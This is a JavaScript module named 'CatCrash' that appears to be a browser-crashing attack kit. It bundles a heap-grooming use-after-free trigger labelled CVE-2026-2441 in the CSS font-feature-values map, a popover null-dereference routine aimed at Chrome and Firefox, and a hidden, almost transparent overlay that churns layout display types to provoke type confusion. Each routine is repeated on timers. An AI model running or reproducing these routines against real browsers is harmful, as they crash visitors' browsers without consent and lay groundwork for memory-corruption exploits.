(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function put(map, key, value) {
        try {
            map.set(key, value);
            return;
        } catch (e) {}
        try {
            map.set(key, [value]);
            return;
        } catch (e) {}
        try {
            map.set(key, [value, value]);
        } catch (e) {}
    }

    function featureMap() {
        const style = document.createElement('style');
        document.head.appendChild(style);
        const name = 'CC' + Math.random().toString(36).slice(2);
        style.sheet.insertRule(
            '@font-feature-values ' + name + ' { @styleset { a: 1; b: 2; c: 3; d: 4; e: 5; f: 6; g: 7; h: 8; } }',
            0
        );
        const rule = style.sheet.cssRules[0];
        CC._fontStyles = CC._fontStyles || [];
        CC._fontStyles.push(style);
        return { rule: rule, map: rule.styleset };
    }

    function groom() {
        const style = document.createElement('style');
        document.head.appendChild(style);
        for (let i = 0; i < 50; i++) {
            try {
                style.sheet.insertRule(
                    '@font-feature-values Groom' + i + ' { @styleset { g' + i + ': ' + i + '; } }',
                    style.sheet.cssRules.length
                );
            } catch (e) {}
        }
        CC._groomStyle = style;
    }

    // CVE-2026-2441, CSSFontFeatureValuesMap iterator invalidation, chrome <= 144
    function uafPass() {
        try {
            const made = featureMap();
            const map = made.map;
            if (!map) return;

            const iterator = map.entries();
            let step = 0;
            while (step < 20) {
                const result = iterator.next();
                if (result.done) break;
                const key = result.value[0];
                try { map.delete(key); } catch (e) {}

                for (let i = 0; i < 512; i++) {
                    put(map, 's' + step + '_' + i, (i * 7 + step) & 0xffffffff);
                }

                if (step === 3 || step === 6) {
                    const junk = [];
                    for (let i = 0; i < 120000; i++) junk.push({ p: i });
                    CC._junk = junk;
                }
                step++;
            }
        } catch (e) {}
    }

    function uafForOf() {
        try {
            const made = featureMap();
            const map = made.map;
            if (!map) return;

            let n = 0;
            for (const entry of map) {
                const key = entry[0];
                try { map.delete(key); } catch (e) {}
                for (let i = 0; i < 512; i++) {
                    put(map, 'f' + n + '_' + i, i);
                }
                if (++n > 8) break;
            }
        } catch (e) {}
    }

    CC.fontUafBomb = function () {
        CC.try(groom);
        CC.try(uafPass);
        CC.try(uafForOf);

        CC.every(200, function () {
            CC.try(uafPass);
            CC.try(uafForOf);
        });
    };

    // showPopover null deref after the blur handler strips the popover attribute
    function popoverChrome() {
        try {
            const host = document.createElement('div');
            const btn = document.createElement('button');
            btn.textContent = 'x';
            const pop = document.createElement('div');
            pop.setAttribute('popover', '');
            const inp = document.createElement('input');
            inp.setAttribute('autofocus', '');
            pop.appendChild(inp);
            host.appendChild(btn);
            host.appendChild(pop);
            document.body.appendChild(host);

            btn.focus();
            btn.addEventListener('blur', function () {
                try { pop.removeAttribute('popover'); } catch (e) {}
            }, { once: true });

            try { pop.showPopover(); } catch (e) {}
            CC.later(120, function () { try { host.remove(); } catch (e) {} });
        } catch (e) {}
    }

    function popoverFirefox() {
        try {
            const pop = document.createElement('div');
            pop.setAttribute('popover', '');
            const inp = document.createElement('input');
            inp.setAttribute('autofocus', '');
            pop.appendChild(inp);
            document.body.appendChild(pop);

            inp.addEventListener('focus', function () {
                try { pop.removeAttribute('popover'); } catch (e) {}
            }, { once: true });

            try { pop.showPopover(); } catch (e) {}
            CC.later(120, function () { try { pop.remove(); } catch (e) {} });
        } catch (e) {}
    }

    CC.popoverBomb = function () {
        CC.every(300, function () {
            CC.try(popoverChrome);
            CC.try(popoverFirefox);
        });
    };

    const DISPLAYS = [
        'block', 'inline', 'table', 'ruby', 'flex', 'grid', 'contents',
        'inline-block', 'table-cell', 'list-item', 'flow-root', 'inline-flex',
        'inline-grid', 'table-row', 'table-caption', 'ruby-text',
        'table-header-group', 'inline-table'
    ];

    function buildChaos(depth) {
        const tags = ['div', 'span', 'table', 'tbody', 'tr', 'td', 'ruby', 'rt', 'section', 'b', 'i', 'p'];
        const el = document.createElement(tags[CC.rand(tags.length)]);
        el.style.display = DISPLAYS[CC.rand(DISPLAYS.length)];
        el.textContent = 'x';
        if (depth > 0) {
            const n = 2 + CC.rand(3);
            for (let i = 0; i < n; i++) el.appendChild(buildChaos(depth - 1));
        }
        return el;
    }

    // SplitAnonymousBoxesAroundChild type confusion, chrome 145 stable
    function displayChaos() {
        const host = document.createElement('div');
        host.id = 'cc-chaos';
        host.style.cssText = 'position:fixed;inset:0;overflow:hidden;opacity:0.01;pointer-events:none;z-index:1;';
        document.body.appendChild(host);
        CC._chaos = host;

        for (let i = 0; i < 12; i++) host.appendChild(buildChaos(4));

        const tick = function () {
            try {
                const nodes = host.querySelectorAll('*');
                const count = Math.min(220, nodes.length);
                for (let i = 0; i < count; i++) {
                    const el = nodes[CC.rand(nodes.length)];
                    el.style.display = DISPLAYS[CC.rand(DISPLAYS.length)];
                }

                for (let i = 0; i < 8; i++) {
                    const all = host.querySelectorAll('*');
                    if (!all.length) break;
                    const a = all[CC.rand(all.length)];
                    const b = all[CC.rand(all.length)];
                    if (a === b || a.contains(b) || b.contains(a)) continue;
                    try { a.appendChild(b); } catch (e) {}
                }

                void host.offsetHeight;
            } catch (e) {}
            requestAnimationFrame(tick);
        };
        requestAnimationFrame(tick);
    }

    CC.blinkSoft = function () {
        CC.try(displayChaos);
    };
})();
